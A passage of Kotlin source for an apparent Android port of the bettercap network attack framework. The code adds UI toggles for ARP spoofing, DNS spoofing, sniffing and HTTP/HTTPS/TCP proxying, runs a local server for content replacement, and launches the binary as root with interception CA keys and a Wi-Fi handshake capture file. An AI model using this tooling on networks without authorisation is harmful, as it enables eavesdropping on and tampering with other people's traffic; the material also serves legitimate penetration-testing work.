                    var h=document.querySelector('ui-main-header'); if(!h) return false;
                    var navs=h.querySelectorAll('ul.navbar-nav'), nav=null;
                    for(var i=0;i<navs.length;i++){ if((navs[i].textContent||'').indexOf('Advanced')!==-1 || (navs[i].innerHTML||'').indexOf('fa-cog')!==-1){ nav=navs[i]; break; } }
                    if(!nav) return false;
                    var lis=nav.querySelectorAll('li'), adv=null;
                    for(var j=0;j<lis.length;j++){ if((lis[j].textContent||'').indexOf('Advanced')!==-1 || (lis[j].innerHTML||'').indexOf('fa-cog')!==-1){ adv=lis[j]; break; } }
                    if(!adv) return false;
                    if(document.getElementById('bc-btn-replace-li')){ labels(); return true; }
                    var sm=null;
                    for(var s=0;s<lis.length;s++){ if(lis[s]===adv) continue; var tt=txt(lis[s]); if(lis[s].querySelector('a') && tt && tt!=='Logout' && tt!=='Advanced'){ sm=lis[s]; break; } }
                    if(!sm) return false;
                    var si=sm.querySelector('i'), pfx='fa';
                    if(si && si.className){ var cl=' '+si.className+' '; if(cl.indexOf(' fas ')!==-1)pfx='fas'; else if(cl.indexOf(' far ')!==-1)pfx='far'; else if(cl.indexOf(' fa-solid ')!==-1)pfx='fa-solid'; }
                    var defs=[{id:'bc-btn-http-li',ic:'fa-exchange-alt',tx:'HTTP',cm:'http.proxy'},{id:'bc-btn-sniff-li',ic:'fa-eye',tx:'Sniff',cm:'net.sniff'},{id:'bc-btn-arp-li',ic:'fa-crosshairs',tx:'ARP',cm:'arp.spoof'},{id:'bc-btn-dns-li',ic:'fa-server',tx:'DNS',cm:'dns.spoof'},{id:'bc-btn-https-li',ic:'fa-lock',tx:'HTTPS',cm:'https.proxy'},{id:'bc-btn-any-li',ic:'fa-random',tx:'Any',cm:'any.proxy'},{id:'bc-btn-tcp-li',ic:'fa-plug',tx:'TCP',cm:'tcp.proxy'},{id:'bc-btn-replace-li',ic:'fa-magic',tx:'Replace',cm:''}];
                    for(var b=0;b<defs.length;b++){
                        var d=defs[b], li=sm.cloneNode(true);
                        li.id=d.id; li.setAttribute('data-bc-label',d.tx); li.style.cursor='pointer';
                        var bs=li.querySelectorAll('.badge,.badge-pill,[class*="badge"]'); for(var q=0;q<bs.length;q++) if(bs[q].parentNode) bs[q].parentNode.removeChild(bs[q]);
                        var a=li.querySelector('a')||li.appendChild(document.createElement('a')); a.className='nav-link'; a.setAttribute('href','#'); a.setAttribute('data-state','off');
                        var ic=a.querySelector('i')||a.insertBefore(document.createElement('i'),a.firstChild); ic.className=pfx+' '+d.ic;
                        var lb=a.querySelector('.nav-text'); if(!lb){ lb=document.createElement('span'); lb.className='nav-text'; a.appendChild(lb); } lb.textContent=d.tx;
                        (function(x,df){ x.onclick=null; x.addEventListener('click',function(e){
                            e.preventDefault(); e.stopPropagation();
                            if(df.id==='bc-btn-replace-li'){ if(window.Android && Android.openReplaceMenu) Android.openReplaceMenu(); return; }
                            var st=x.getAttribute('data-state')||'off', nx=st==='off'?'on':'off'; x.setAttribute('data-state',nx);
                            if(nx==='on'){ if(x.classList)x.classList.add('bc-extra-on'); } else { if(x.classList)x.classList.remove('bc-extra-on'); }
                            scmd(df.cm+' '+nx);
                        }); })(a,d);
                        nav.insertBefore(li,adv);
                    }
                    labels(); if(window.setReplaceButtonActive) window.setReplaceButtonActive($initActive); return true;
                }
                var tr=0, tm=setInterval(function(){ if(add()) clearInterval(tm); else if(++tr>120) clearInterval(tm); labels(); },500);
            })();
        """.trimIndent()
        webView.evaluateJavascript(js, null)
    }

    private fun showLogDialog() {
        Thread {
            val r = trySuCommand("tail -100 /data/local/tmp/bettercap.log 2>/dev/null || echo '(log vazio)'")
            runOnUiThread { AlertDialog.Builder(this).setTitle("bettercap.log").setMessage(r.output).setPositiveButton("OK", null).show() }
        }.start()
    }

    private inner class ReplacementServer(port: Int, private val rootDir: File) : NanoHTTPD(port) {
        private fun mime(n: String): String = when {
            n.endsWith(".jpg") || n.endsWith(".jpeg") -> "image/jpeg"; n.endsWith(".png") -> "image/png"
            n.endsWith(".gif") -> "image/gif"; n.endsWith(".webp") -> "image/webp"; n.endsWith(".bmp") -> "image/bmp"
            n.endsWith(".svg") -> "image/svg+xml"; n.endsWith(".mp4") -> "video/mp4"; n.endsWith(".webm") -> "video/webm"
            n.endsWith(".ogv") -> "video/ogg"; n.endsWith(".mov") -> "video/quicktime"; n.endsWith(".mkv") -> "video/x-matroska"
            n.endsWith(".3gp") -> "video/3gpp"; n.endsWith(".js") -> "application/javascript"; n.endsWith(".css") -> "text/css"
            n.endsWith(".html") -> "text/html"; else -> "application/octet-stream"
        }
        private fun hdr(s: IHTTPSession, name: String): String? { for ((k, v) in s.headers) if (k.equals(name, true)) return v; return null }
        override fun serve(s: IHTTPSession): Response {
            var cl = s.uri.trimStart('/'); if (cl.isEmpty()) cl = "index.html"
            if (cl.contains("..")) return newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found")
            val f = File(rootDir, cl); if (!f.exists() || !f.isFile) return newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found")
            val m = mime(f.name.lowercase(Locale.US)); val tot = f.length()
            if (tot <= 0) {
                val e = newFixedLengthResponse(Response.Status.OK, m, ByteArrayInputStream(ByteArray(0)), 0L)
                e.addHeader("Access-Control-Allow-Origin", "*"); e.addHeader("Accept-Ranges", "bytes"); return e
            }
            val rng = hdr(s, "range")
            if (rng != null && rng.startsWith("bytes=")) {
                try {
                    val sp = rng.substringAfter("bytes=").substringBefore(",").split("-")
                    var st = sp.getOrNull(0)?.toLongOrNull() ?: -1L; var en = sp.getOrNull(1)?.toLongOrNull() ?: -1L
                    if (st < 0 && en > 0) { st = (tot - en).coerceAtLeast(0); en = tot - 1 } else { if (st < 0) st = 0; if (en < 0 || en >= tot) en = tot - 1 }
                    if (st in 0 until tot && en >= st && en < tot) {
                        val len = en - st + 1; val fis = FileInputStream(f); fis.channel.position(st)
                        val r = newFixedLengthResponse(Response.Status.PARTIAL_CONTENT, m, fis, len)
                        r.addHeader("Content-Range", "bytes $st-$en/$tot"); r.addHeader("Accept-Ranges", "bytes"); r.addHeader("Access-Control-Allow-Origin", "*"); return r
                    }
                } catch (_: Throwable) {}
            }
            val fis = FileInputStream(f)
            val r = newFixedLengthResponse(Response.Status.OK, m, fis, tot)
            r.addHeader("Accept-Ranges", "bytes"); r.addHeader("Access-Control-Allow-Origin", "*"); return r
        }
    }

    private inner class AssetServer(port: Int) : NanoHTTPD(port) {
        override fun serve(s: IHTTPSession): Response {
            var p = s.uri; if (p == "/" || p.isEmpty()) p = "/index.html"
            val cl = p.removePrefix("/")
            val m = when {
                cl.endsWith(".html") -> "text/html"; cl.endsWith(".js") -> "application/javascript"; cl.endsWith(".css") -> "text/css"
                cl.endsWith(".png") -> "image/png"; cl.endsWith(".jpg") || cl.endsWith(".jpeg") -> "image/jpeg"; cl.endsWith(".svg") -> "image/svg+xml"
                cl.endsWith(".json") || cl.endsWith(".map") -> "application/json"; cl.endsWith(".ico") -> "image/x-icon"; cl.endsWith(".woff") -> "font/woff"
                cl.endsWith(".woff2") -> "font/woff2"; cl.endsWith(".ttf") -> "font/ttf"; else -> "application/octet-stream"
            }
            return try {
                val b = assets.open("ui/$cl").use { it.readBytes() }
                newFixedLengthResponse(Response.Status.OK, m, ByteArrayInputStream(b), b.size.toLong())
            } catch (_: Throwable) {
                try { val b = assets.open("ui/index.html").use { it.readBytes() }; newFixedLengthResponse(Response.Status.OK, "text/html", ByteArrayInputStream(b), b.size.toLong()) }
                catch (_: Throwable) { newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found") }
            }
        }
    }

    private inner class MockApiServer(port: Int) : NanoHTTPD(port) {
        private fun cors(r: Response): Response {
            r.addHeader("Access-Control-Allow-Origin", "*"); r.addHeader("Access-Control-Allow-Methods", "GET,POST,OPTIONS"); r.addHeader("Access-Control-Allow-Headers", "Content-Type,Authorization"); return r
        }
        override fun serve(s: IHTTPSession): Response {
            if (s.method == Method.OPTIONS) return cors(newFixedLengthResponse(Response.Status.OK, "text/plain", ""))
            return when {
                s.uri == "/api/session" && s.method == Method.GET -> cors(newFixedLengthResponse(Response.Status.OK, "application/json", loadMockSession()))
                s.uri == "/api/session" && s.method == Method.POST -> { val b = HashMap<String, String>(); try { s.parseBody(b) } catch (_: Throwable) {}; cors(newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\":true}")) }
                s.uri.startsWith("/api/events") -> cors(newFixedLengthResponse(Response.Status.OK, "application/json", "[]"))
                s.uri.startsWith("/api/") -> cors(newFixedLengthResponse(Response.Status.OK, "application/json", "{}"))
                else -> cors(newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found"))
            }
        }
    }

    private fun loadMockSession(): String = try { assets.open("mock_session.json").use { it.readBytes().toString(Charsets.UTF_8) } } catch (_: Throwable) { "{\"version\":\"2.43.0\",\"os\":\"android\",\"arch\":\"amd64\",\"active\":true,\"modules\":[],\"lan\":{\"hosts\":[]}}" }

    private fun startMockApiServer() { try { mockApiServer?.stop(); mockApiServer = MockApiServer(API_PORT).also { it.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false) } } catch (t: Throwable) { throw t } }
    private fun startPreviewServer() { try { previewServer?.stop(); previewServer = AssetServer(UI_PORT).also { it.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false) } } catch (t: Throwable) { throw t } }

    private fun updateSplashStatus(t: String) = runOnUiThread { webView.evaluateJavascript("var e=document.getElementById('status'); if(e)e.innerText='${t.replace("'", "\\'")}';", null) }
    private fun updateSplashError(t: String) = runOnUiThread {
        val es = t.replace("'", "\\'")
        webView.evaluateJavascript("var sp=document.getElementById('spinner'); if(sp)sp.style.display='none'; var e=document.getElementById('status'); if(e){e.innerText='Erro: $es'; e.style.color='#ff6b6b';}", null)
    }

    private fun buildSplashHtml(): String {
        var logo = ""
        try { assets.open("ui/assets/images/logo.png").use { logo = "data:image/png;base64," + Base64.encodeToString(it.readBytes(), Base64.NO_WRAP) } } catch (_: Throwable) {}
        val img = if (logo.isNotEmpty()) "<img class='logo' src='$logo' alt='Bettercap'/>" else ""
        return "<!DOCTYPE html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'><style>" +
                "html,body{margin:0;height:100%;background:#111315;color:#e8eaed;font-family:monospace;display:flex;align-items:center;justify-content:center;}" +
                ".wrap{text-align:center;padding:24px;max-width:85%;}.logo{width:120px;height:120px;object-fit:contain;margin-bottom:16px;}" +
                "h1{font-size:1.4rem;color:#00d492;margin:0 0 6px;}.credit{font-size:.95rem;color:#9aa0a6;margin-bottom:22px;}" +
                ".spinner{width:32px;height:32px;border:3px solid #2a2e33;border-top-color:#00d492;border-radius:50%;animation:spin 1s linear infinite;margin:0 auto 14px;}" +
                "@keyframes spin{to{transform:rotate(360deg);}}#status{font-size:.9rem;color:#bdc1c6;margin-bottom:16px;}" +
                ".btn{background:#1e2127;color:#00d492;border:1px solid #00d492;padding:8px 18px;border-radius:6px;font-family:inherit;font-size:.85rem;cursor:pointer;margin:4px;}" +
                ".btn-danger{background:#3a1e1e;color:#ff6b6b;border-color:#ff6b6b;}#diagOverlay{display:none;position:fixed;inset:0;background:#0d0f12;color:#e8eaed;z-index:99999;padding:16px;overflow:auto;text-align:left;}" +
                "#diagOverlay pre{white-space:pre-wrap;word-break:break-word;font-size:.8rem;}" +
                "</style><script>function showDiag(t){document.getElementById('diagText').innerText=t;document.getElementById('diagOverlay').style.display='block';}" +
                "function hideDiag(){document.getElementById('diagOverlay').style.display='none';}</script></head><body><div class='wrap'>$img" +
                "<h1>Bettercap</h1><div class='credit'>Port Android por Fabinhojcr</div><div id='spinner' class='spinner'></div>" +
                "<div id='status'>Preparando ambiente...</div><div>" +
                "<button class='btn' onclick='Android.openLog()'>Ver log</button>" +
                "<button class='btn' onclick='Android.openLogcat()'>Logcat / Rede</button>" +
                "<button class='btn' onclick='Android.startLogcat()'>Iniciar Logcat</button>" +
                "<button class='btn btn-danger' onclick='Android.stopLogcat()'>Parar Logcat</button>" +
                "<button class='btn' onclick='Android.runDiag()'>Diagnostico root</button>" +
                "<button class='btn btn-danger' onclick='Android.closeApp()'>Fechar app</button></div></div>" +
                "<div id='diagOverlay'><button class='btn' onclick='hideDiag()'>Voltar</button><pre id='diagText'></pre></div></body></html>"
    }

    private fun copyAssetDir(p: String, dest: File) {
        val ch = assets.list(p) ?: return
        if (ch.isEmpty()) { dest.parentFile?.mkdirs(); assets.open(p).use { i -> dest.outputStream().use { o -> i.copyTo(o) } } }
        else { dest.mkdirs(); for (c in ch) copyAssetDir("$p/$c", File(dest, c)) }
    }

    private fun pickBinaryAsset(): String {
        for (abi in Build.SUPPORTED_ABIS) {
            if (abi.startsWith("arm64")) return "bettercap_android_arm64"
            if (abi.startsWith("x86_64")) return "bettercap_android_x86_64"
        }
        throw RuntimeException("ABI nao suportada: ${Build.SUPPORTED_ABIS.joinToString()}")
    }

    private fun startBettercap(): Boolean {
        val an = pickBinaryAsset()
        val cb = File(cacheDir, an)
        assets.open(an).use { i -> cb.outputStream().use { o -> i.copyTo(o) } }; cb.setExecutable(true, false)
        val cu = File(cacheDir, "ui"); cu.deleteRecursively(); copyAssetDir("ui", cu)
        val cap = File(cacheDir, "bettercap-ui.cap")
        cap.writeText(
            "set api.rest.address 127.0.0.1\nset api.rest.port $API_PORT\nset api.rest.username user\nset api.rest.password pass\n" +
            "set http.server.address 127.0.0.1\nset http.server.port $UI_PORT\nset http.server.path /data/local/tmp/ui\n" +
            "set net.show.sort ip asc\n" +
            "set https.server.certificate /data/local/tmp/bettercap-httpd.cert.pem\nset https.server.key /data/local/tmp/bettercap-httpd.key.pem\n" +
            "set https.proxy.certificate /data/local/tmp/bettercap-ca.cert.pem\nset https.proxy.key /data/local/tmp/bettercap-ca.key.pem\n" +
            "set dns.proxy.certificate /data/local/tmp/bettercap-ca.cert.pem\nset dns.proxy.key /data/local/tmp/bettercap-ca.key.pem\n" +
            "set zerogod.advertise.certificate /data/local/tmp/bettercap-zerogod.cert.pem\nset zerogod.advertise.key /data/local/tmp/bettercap-zerogod.key.pem\n" +
            "set wifi.handshakes.file /data/local/tmp/bettercap-wifi-handshakes.pcap\napi.rest on\nhttp.server on\n"
        )
        val cmd = "pkill -9 -x bettercap 2>/dev/null || true; sleep 2; " +
                "mkdir -p /data/local/tmp/home /data/local/tmp/caplets /data/local/tmp/ui 2>/dev/null || true; " +
                "rm -f /data/local/tmp/bettercap 2>/dev/null || true; rm -rf /data/local/tmp/ui 2>/dev/null || true; " +
                "cp ${cb.absolutePath} /data/local/tmp/bettercap && chmod 700 /data/local/tmp/bettercap && " +
                "cp -r ${cu.absolutePath} /data/local/tmp/ui && chmod -R 755 /data/local/tmp/ui && " +
                "cp ${cap.absolutePath} /data/local/tmp/bettercap-ui.cap && cd /data/local/tmp && export HOME=/data/local/tmp/home && " +
                "/data/local/tmp/bettercap -version || { echo EXEC_FAIL; exit 1; }; " +
                "GW=\$(ip route 2>/dev/null | awk '/^default/ {print \$3; exit}'); [ -z \"\$GW\" ] && GW=192.168.1.1; " +
                "echo \"gateway=\$GW\" > /data/local/tmp/bettercap.log; " +
                "( /data/local/tmp/bettercap -no-history -caplets-path /data/local/tmp/caplets -gateway-override \$GW -caplet /data/local/tmp/bettercap-ui.cap >> /data/local/tmp/bettercap.log 2>&1 < /dev/null & ) && echo started"
        val r = trySuCommand(cmd)
        Log.i(TAG, "startBettercap ok=${r.ok} exit=${r.exit} out=${r.output.trim()}")
        if (!r.ok) { lastStartupError = "su falhou (exit=${r.exit}): ${r.output.trim()}"; return false }
        if (!r.output.contains("started")) { lastStartupError = "sem 'started': ${r.output.trim()}"; return false }
        return true
    }

    private fun waitForPort(port: Int, timeoutMs: Long): Boolean {
        val dl = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < dl) {
            try { Socket("127.0.0.1", port).use { return true } } catch (_: Exception) { Thread.sleep(250) }
        }
        return false
    }
}
